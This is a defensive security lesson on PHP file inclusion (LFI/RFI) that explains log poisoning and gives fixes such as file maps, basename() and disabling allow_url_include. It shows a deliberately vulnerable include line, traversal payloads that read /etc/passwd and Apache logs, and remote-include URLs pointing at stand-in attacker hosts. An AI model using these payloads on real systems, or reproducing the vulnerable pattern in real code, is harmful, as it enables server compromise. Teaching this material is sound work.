# Lesson 7 — File Inclusion (LFI / RFI)

Lesson notes from the cybersecurity learning discussions (priority order), companion to the lab files in `../104-labs/`. Examples are for isolated lab environments only — your own VMs / lab apps, never real systems.

---

**What it is**
Path Traversal's dangerous sibling. Traversal: the app **reads** a file you name. Inclusion: the app **executes** the file you name — it loads it as part of its own code.

Vulnerable pattern, classic in PHP (this bug's home language):
```php
<?php include($_GET['page'] . '.php'); ?>   // a "load this page" feature
```
Normal request: `?page=home` → runs `home.php` ✔

The app takes a filename from you and hands it to the language's `include` — and `include` doesn't display the file, it **runs** it. Whatever you point it at becomes part of the program.

**LFI — Local File Inclusion: pointing it at files already on the server**

```
?page=../../../../etc/passwd
```
Here's the twist vs traversal: `/etc/passwd` isn't PHP, so `include` can't run it — it just dumps it as text. So LFI alone often looks like traversal (file disclosure, source code, configs, `.env`). The escalation is what makes LFI famous:

**Log poisoning — the two-step that turns reading into running:**
1. The server's access log records every request, including your User-Agent. So you send a request with a small PHP snippet hidden in the User-Agent string. That text is now **written into a file on the server** — the log.
2. You include the log file: `?page=../../../../var/log/apache2/access.log`
3. `include` opens the log, finds your snippet among the log lines, and **executes it as PHP**. The surrounding log lines are just printed as garbage; your code runs with the web server's privileges.

Read-access became code execution, using a file the attacker got to write into *indirectly*. Any file whose contents the attacker can influence — logs, uploaded profile pictures with code hidden in metadata, session files — is a candidate for the same trick.

**RFI — Remote File Inclusion: pointing it at a file on the *attacker's* server**

If the app (and PHP config, `allow_url_include`) permits including a URL:
```
?page=http://attacker.example/shell.txt
```
The server fetches a file from the attacker's machine and runs it as its own code. No two-step, no poisoning — direct remote code execution in one request. This is why RFI is rarer today: modern PHP ships with that setting off by default, precisely because of this bug class. LFI needs a chain; RFI needed only a URL.

**LFI vs Traversal — same root, different sink**
```
Traversal:  open("../../etc/passwd")        → file is READ to you
LFI:        include("../../etc/passwd")     → file is RUN by the app (or read if it isn't code)
RFI:        include("http://evil/x.txt")    → attacker's file is RUN by the app
```
One unsanitised filename input, three outcomes depending on which function it lands in. In code review, `include / require / include_once` (PHP), or any dynamic template/module loader fed by user input in other languages, is the red flag — Python and Node have equivalents whenever a user-controlled name decides which module or template gets loaded and executed.

**The fix — same instinct, for the fourth time**

**1. Never let input choose a file to include.** Map a key to a fixed set, exactly like the traversal fix:
```php
$pages = ['home' => 'home.php', 'about' => 'about.php'];
include($pages[$_GET['page']] ?? 'home.php');
```
User supplies a *key*, the server owns the *filenames*. There is no string of theirs in the path at all.

**2. If a name must pass through:** allowlist of permitted filenames only, strip directory components entirely (`basename()` — `../../../../etc/passwd` collapses to just `passwd`, which then doesn't exist in your pages folder), and hard-code the directory and extension yourself.

**3. Kill RFI at the config level:** `allow_url_include = Off` — includes should only ever be local, known files. And run the web server as a user that can't read logs it has no business including, can't read other apps' files, etc. — containment again, so a successful inclusion lands in a small box.

Memory hook for the pair: **#6 Traversal = "show me that file." #7 Inclusion = "run that file."** Same `../` to get there, completely different severity once the file can be one the attacker influenced.

---

## Memory Map — #7 File Inclusion (LFI / RFI) (tiny)

```
#7 FILE INCLUSION — user input picks a file the app INCLUDES = EXECUTES
  vs #6: traversal READS a file · inclusion RUNS it — one step to code exec
  LFI: local file included (config, source, logs…)
       escalation: LOG POISONING — get code into a log file,
       then include the log → your code runs
  RFI: remote URL included — attacker's hosted file runs on your server
  FIX: key → FIXED file map (user picks a NAME, server picks the file) ·
       basename() as backup · allow_url_include = Off (kills RFI)
```
